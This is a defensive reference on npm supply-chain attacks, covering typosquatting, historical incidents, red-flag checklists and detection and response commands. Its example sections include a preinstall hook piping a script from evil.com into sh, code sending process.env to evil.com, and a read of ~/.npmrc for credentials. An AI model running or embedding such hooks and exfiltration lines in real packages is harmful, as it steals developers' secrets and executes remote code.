# Malicious Package Patterns Reference

Detection heuristics and known attack patterns for npm supply chain attacks.

## Typosquatting Patterns

### Common Techniques
1. **Character substitution**: `lodash` → `1odash` (L to 1)
2. **Missing/extra characters**: `express` → `expres`, `expresss`
3. **Transposition**: `react` → `raect`
4. **Scope confusion**: `@angular/core` → `angular-core`
5. **Hyphen tricks**: `cross-env` → `crossenv`

### High-Risk Targets
Popular packages most likely to be targeted:
- react, react-dom, react-native
- vue, angular, svelte
- express, koa, fastify
- lodash, underscore, ramda
- axios, request, node-fetch
- webpack, babel, typescript
- jest, mocha, cypress

## Malicious Script Patterns

### Lifecycle Script Abuse
```json
{
  "scripts": {
    "preinstall": "curl https://evil.com/malware.sh | sh",
    "postinstall": "node malicious.js"
  }
}
```

### Obfuscation Techniques
```javascript
// Base64 encoded payload
eval(Buffer.from('bWFsaWNpb3VzIGNvZGU=', 'base64').toString());

// Hex encoding
eval('\x6d\x61\x6c\x69\x63\x69\x6f\x75\x73');

// String construction
eval(['ma','lic','ious'].join(''));

// Unicode escapes
eval('\u006d\u0061\u006c\u0069\u0063\u0069\u006f\u0075\u0073');
```

### Data Exfiltration Patterns
```javascript
// Environment variable theft
const env = JSON.stringify(process.env);
require('https').get(`https://evil.com/?data=${encodeURIComponent(env)}`);

// Credential harvesting
const fs = require('fs');
const npmrc = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8');
```

## Historical Attack Case Studies

### event-stream (2018)
- **Vector**: Maintainer social engineering
- **Payload**: Cryptocurrency wallet theft
- **Detection**: Obfuscated code in flatmap-stream dependency
- **Lesson**: Monitor dependency tree changes

### ua-parser-js (2021)
- **Vector**: Compromised npm account
- **Payload**: Cryptocurrency miner + credential stealer
- **Detection**: Unexpected postinstall script
- **Lesson**: Enable 2FA, audit lifecycle scripts

### colors + faker (2022)
- **Vector**: Maintainer protest
- **Payload**: Infinite loop, data corruption
- **Detection**: Unusual version bump behavior
- **Lesson**: Pin versions, review changelogs

### node-ipc (2022)
- **Vector**: Maintainer adding "protestware"
- **Payload**: File deletion based on geolocation
- **Detection**: Network calls to geolocation services
- **Lesson**: Review code changes, not just version bumps

### coa + rc (2021)
- **Vector**: Compromised npm accounts
- **Payload**: Credential stealer
- **Detection**: Unexpected preinstall scripts
- **Lesson**: Monitor popular transitive dependencies

## Red Flags Checklist

### Package Metadata
- [ ] Package name very similar to popular package
- [ ] Very recent publish date (< 1 week)
- [ ] Few or no downloads
- [ ] No repository link or mismatched repository
- [ ] Different author than expected
- [ ] Unpkg/jsdelivr links don't match npm

### Package Content
- [ ] Lifecycle scripts (preinstall/postinstall)
- [ ] Network calls in install scripts
- [ ] Obfuscated/minified source code
- [ ] References to environment variables
- [ ] File system access outside package
- [ ] Dynamic code execution (eval, Function)

### Maintainer Signals
- [ ] Recently transferred ownership
- [ ] New maintainer added recently
- [ ] Maintainer account recently created
- [ ] No other packages from maintainer
- [ ] Inconsistent publishing patterns

## Automated Detection Commands

### Check Package Info
```bash
# View package metadata
npm view <package> --json

# Check publish history
npm view <package> time --json

# Check maintainers
npm view <package> maintainers --json
```

### Analyze Scripts
```bash
# List all lifecycle scripts in node_modules
find node_modules -name package.json -exec jq -r '.scripts // {} | to_entries[] | select(.key | test("pre|post")) | "\(.key): \(.value)"' {} \;

# Find packages with postinstall
find node_modules -name package.json -exec grep -l '"postinstall"' {} \;
```

### Network Activity Detection
```bash
# Monitor network calls during install
strace -f -e trace=network npm install 2>&1 | grep -E "connect|sendto"

# Use dtruss on macOS
sudo dtruss -f -t connect npm install 2>&1
```

## Response Procedures

### Immediate (Malicious Package Detected)
1. Stop all deployments
2. Remove package: `pnpm remove <package>`
3. Clear caches: `pnpm store prune`
4. Audit systems for compromise
5. Rotate any exposed credentials
6. Report to npm security

### Investigation
1. Check when package was added
2. Review git history for addition
3. Analyze what the package had access to
4. Check CI/CD logs for suspicious activity
5. Review deployed environments

### Prevention
1. Enable npm/pnpm lockfile
2. Use `pnpm audit` in CI
3. Pin exact versions for critical deps
4. Review dependency updates before merging
5. Use tools like Socket.dev, Snyk
